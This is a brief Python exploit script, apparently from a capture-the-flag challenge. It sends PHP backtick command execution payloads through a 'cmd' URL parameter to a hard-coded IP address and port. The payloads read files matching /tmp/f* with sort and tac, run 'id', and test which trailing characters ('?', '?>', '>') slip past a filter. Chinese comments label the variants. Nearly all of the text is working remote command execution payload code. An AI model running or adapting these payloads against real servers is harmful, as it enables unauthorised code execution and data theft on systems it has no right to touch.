import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    print(f"[{label:34}] php={php!r:26} net={b[80:][:120]!r}")

print("=== 最短读旗（3 种都能出）===")
run("反引号 + ?",          "`sort /tmp/f*`?")
run("echo 函数式 + ?>",    "echo(`sort /tmp/f*`)?>")
run("print 函数式 + ?>",   "print(`sort /tmp/f*`)?>")
print("=== 你那条的 ? 版本 ===")
run("echo `tac /tmp/f*`?", "echo `tac /tmp/f*`?")
run("`tac /tmp/f*`?",      "`tac /tmp/f*`?")
print("=== 确认 ? 与 > 的差别 ===")
run("print(`id`) [无门槛]",  "print(`id`)")
run("print(`id`)?         ", "print(`id`)?")
run("print(`id`)>         ", "print(`id`)>")
